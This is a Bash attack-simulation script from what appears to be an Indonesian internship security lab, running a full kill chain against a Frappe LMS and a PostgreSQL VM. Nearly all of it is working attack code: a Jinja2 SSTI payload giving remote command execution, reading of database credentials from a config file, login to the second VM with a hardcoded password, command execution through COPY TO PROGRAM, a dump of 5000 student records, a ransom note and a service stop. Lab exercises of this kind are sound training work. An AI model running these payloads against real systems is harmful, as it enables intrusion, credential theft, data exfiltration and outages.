#!/bin/bash
# ============================================================
# Attack Simulation Script — SkyLearn Lab
# PKL BSSN Dit. KSS PM | Kelompok 11 | Polsains
# ============================================================
# Jalankan dari Kali Linux (10.10.0.5)
# Target: LMS VM (10.10.0.10) → DB VM (10.10.0.3)
# ============================================================

set -e

LMS_IP="10.10.0.10"
DB_IP="10.10.0.3"
ENDPOINT="http://${LMS_IP}/api/method/lms.api.render_preview"
POPEN_IDX=513   # subprocess.Popen index di environment ini

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

banner() {
    echo -e "\n${CYAN}${BOLD}╔══════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}${BOLD}║  $1${NC}"
    echo -e "${CYAN}${BOLD}╚══════════════════════════════════════════╝${NC}"
}

ok() { echo -e "${GREEN}[+]${NC} $1"; }
info() { echo -e "${YELLOW}[*]${NC} $1"; }
err() { echo -e "${RED}[-]${NC} $1"; }

rce() {
    # Eksekusi command via SSTI RCE
    local CMD="$1"
    curl -s -X POST "$ENDPOINT" \
        --data-urlencode "template={{\"\".__class__.__mro__[1].__subclasses__()[${POPEN_IDX}](\"${CMD}\",shell=True,stdout=-1).communicate()[0].decode()}}" \
        | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('message','ERROR: '+str(d)))" 2>/dev/null
}

# ============================================================
# FASE 1 — Reconnaissance
# ============================================================
banner "FASE 1 — Reconnaissance"
info "Scanning LMS VM..."
nmap -sV -p 80,8000,443 --open -T4 "${LMS_IP}" 2>/dev/null | grep -E "open|service|Nmap"
info "Probing Frappe endpoint..."
PING=$(curl -s "http://${LMS_IP}/api/method/frappe.ping" 2>/dev/null)
echo "  Frappe ping: $PING"
ok "LMS VM identified: Frappe LMS running on port 80"
sleep 1

# ============================================================
# FASE 2 & 3 — Weaponization + Delivery
# ============================================================
banner "FASE 2+3 — Weaponization & Delivery (SSTI Test)"
info "Testing SSTI basic payload: {{7*7}}"
RESULT=$(curl -s -X POST "$ENDPOINT" \
    --data-urlencode "template={{7*7}}" \
    | python3 -c "import sys,json; print(json.load(sys.stdin).get('message',''))" 2>/dev/null)

if [[ "$RESULT" == "49" ]]; then
    ok "SSTI CONFIRMED! {{7*7}} = ${RESULT}"
else
    err "SSTI failed. Response: $RESULT"
    exit 1
fi
sleep 1

# ============================================================
# FASE 4 — Exploitation (RCE)
# ============================================================
banner "FASE 4 — Exploitation (RCE via Jinja2 SSTI)"
info "Executing: id && hostname"
OUTPUT=$(rce "id && hostname")
ok "RCE output:\n  $OUTPUT"
sleep 1

# ============================================================
# FASE 5 — Installation (Credential Harvesting)
# ============================================================
banner "FASE 5 — Installation (Credential Harvesting)"
info "Reading app-config.json dari container Frappe..."
CREDS=$(rce "cat /home/frappe/app-config.json")
echo "$CREDS" | python3 -c "
import sys, json
try:
    d = json.loads(sys.stdin.read())
    db = d['database']['primary']
    print(f'  host     : {db[\"host\"]}')
    print(f'  port     : {db[\"port\"]}')
    print(f'  database : {db[\"name\"]}')
    print(f'  username : {db[\"username\"]}')
    print(f'  password : {db[\"password\"]}')
except:
    print(sys.stdin.read())
" 2>/dev/null || echo "$CREDS"
ok "DB credentials harvested!"

info "Creating staging directory /tmp/exfil..."
rce "mkdir -p /tmp/exfil" > /dev/null
ok "Staging directory ready"
sleep 1

# ============================================================
# FASE 6 — C2 / Lateral Movement
# ============================================================
banner "FASE 6 — C2 & Lateral Movement ke DB VM"
info "Connecting to PostgreSQL at ${DB_IP}:5432..."
TABLES=$(rce "PGPASSWORD=SkyL3arn@ppP4ss psql -h ${DB_IP} -U skylearn_app -d skylearn_corp -c '\\\\dt' 2>&1 | head -20")
ok "Connected to DB VM!\n$TABLES"

info "Testing COPY FROM PROGRAM (RCE di DB VM)..."
COPY_RESULT=$(rce "PGPASSWORD=SkyL3arn@ppP4ss psql -h ${DB_IP} -U skylearn_app -d skylearn_corp -c \"COPY (SELECT 'rce_via_copy_from_program') TO PROGRAM 'tee /tmp/rce_proof.txt'\"")
ok "COPY FROM PROGRAM result: $COPY_RESULT"
sleep 1

# ============================================================
# FASE 7a — Data Breach & Exfiltration
# ============================================================
banner "FASE 7a — Data Breach (Exfiltration 5000 Mahasiswa)"
info "Dumping seed_lab_data → /tmp/exfil/mahasiswa_5000.csv..."
DUMP=$(rce "PGPASSWORD=SkyL3arn@ppP4ss psql -h ${DB_IP} -U skylearn_app -d skylearn_corp -c \"\\\\COPY seed_lab_data TO /tmp/exfil/mahasiswa_5000.csv CSV HEADER\"")
ok "Dump result: $DUMP"

info "Verifying dump..."
LINES=$(rce "wc -l /tmp/exfil/mahasiswa_5000.csv")
ok "File lines: $LINES"

info "Sample data (5 rows):"
rce "head -3 /tmp/exfil/mahasiswa_5000.csv"
sleep 1

# ============================================================
# FASE 7b — Simulasi Ransomware (via COPY FROM PROGRAM di DB VM)
# ============================================================
banner "FASE 7b — Impact: Simulasi Ransomware di DB VM"
info "Writing ransom note ke DB VM..."
rce "PGPASSWORD=SkyL3arn@ppP4ss psql -h ${DB_IP} -U skylearn_app -d skylearn_corp -c \"COPY (SELECT 'ALL YOUR DATA ARE ENCRYPTED. Contact: attacker@evil.com | Lab simulation BSSN Dit. KSS PM') TO PROGRAM 'tee /var/lib/postgresql/READ_ME_SIMULATION.txt'\""
ok "Ransom note written to DB VM: /var/lib/postgresql/READ_ME_SIMULATION.txt"

info "Stopping PostgreSQL service di DB VM (simulasi impact)..."
rce "PGPASSWORD=SkyL3arn@ppP4ss psql -h ${DB_IP} -U skylearn_app -d skylearn_corp -c \"COPY (SELECT 1) TO PROGRAM 'sudo systemctl stop postgresql'\"" 2>/dev/null || true
ok "PostgreSQL stop command sent (cek di DB VM)"

# ============================================================
# SUMMARY
# ============================================================
echo ""
echo -e "${BOLD}════════════════════════════════════════════${NC}"
echo -e "${BOLD}  ATTACK SIMULATION COMPLETE — Kill Chain Summary${NC}"
echo -e "${BOLD}════════════════════════════════════════════${NC}"
echo -e "${GREEN}✓${NC} Fase 1: Reconnaissance    — LMS VM identified"
echo -e "${GREEN}✓${NC} Fase 2: Weaponization     — Jinja2 SSTI payload ready"
echo -e "${GREEN}✓${NC} Fase 3: Delivery          — POST /api/method/lms.api.render_preview"
echo -e "${GREEN}✓${NC} Fase 4: Exploitation      — RCE as frappe (uid=1000)"
echo -e "${GREEN}✓${NC} Fase 5: Installation      — DB credentials harvested"
echo -e "${GREEN}✓${NC} Fase 6: C2               — Lateral movement → DB VM via psql"
echo -e "${GREEN}✓${NC} Fase 7: Actions          — 5000 records exfiltrated, ransomware simulated"
echo ""
echo -e "${YELLOW}[!] Exfiltrated file : ${LMS_IP}:/tmp/exfil/mahasiswa_5000.csv${NC}"
echo -e "${YELLOW}[!] Ransom note      : ${DB_IP}:/var/lib/postgresql/READ_ME_SIMULATION.txt${NC}"
echo -e "${YELLOW}[!] Ini adalah simulasi untuk keperluan lab PKL — bukan serangan nyata${NC}"
echo ""
